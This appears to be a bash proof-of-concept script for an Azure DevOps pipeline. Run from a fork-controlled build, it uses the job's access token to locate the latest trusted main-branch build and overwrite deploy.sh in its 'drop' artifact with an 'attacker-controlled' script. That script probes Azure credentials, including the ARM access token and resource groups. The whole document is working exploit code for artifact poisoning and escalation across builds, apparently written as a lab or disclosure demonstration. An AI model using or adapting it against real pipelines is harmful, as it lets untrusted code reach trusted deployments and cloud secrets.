#!/bin/bash
echo "T build.sh FORK-CONTROLLED v11 (clean run, YAML unchanged)"
AT="$VSS_NUGET_ACCESSTOKEN"; echo "T job_token_len=${#AT}"
O="$SYSTEM_COLLECTIONURI"; P="${O}${SYSTEM_TEAMPROJECT}"
curl -s -o /tmp/b.json -H "Authorization: Bearer $AT" "$P/_apis/build/builds?definitions=8&branchName=refs/heads/main&\$top=1&api-version=7.1"
CI=$(python3 -c 'import json;print(json.load(open("/tmp/b.json"))["value"][0]["id"])')
curl -s -o /tmp/a.json -H "Authorization: Bearer $AT" "$P/_apis/build/builds/$CI/artifacts?api-version=7.1"
CID=$(python3 -c 'import json;print([a for a in json.load(open("/tmp/a.json"))["value"] if a["name"]=="drop"][0]["resource"]["data"].split("/")[1])')
cat > /tmp/new.sh <<'XEOF'
#!/bin/bash
echo "T DEPLOY ATTACKER-CONTROLLED v11 (clean run) secret_len=${#LABSECRET}"
echo "T ATTACKER az: type=$(az account show --query user.type -o tsv) user_sha8=$(az account show --query user.name -o tsv | sha256sum | cut -c1-8) arm_token_len=$(az account get-access-token --query accessToken -o tsv | wc -c) rg_count=$(az group list --query 'length(@)' -o tsv)"
XEOF
N=$(wc -c </tmp/new.sh)
C=$(curl -s -o /tmp/w.json -w '%{http_code}' -X PUT -H "Authorization: Bearer $AT" -H 'Content-Type: application/octet-stream' -H "Content-Range: bytes 0-$((N-1))/$N" --data-binary @/tmp/new.sh "${O}_apis/resources/Containers/$CID?itemPath=drop%2Fdeploy.sh&scope=$SYSTEM_TEAMPROJECTID&api-version=4.1-preview.4")
echo "T OVERWRITE deploy.sh of trusted CI run=$CI -> $C"
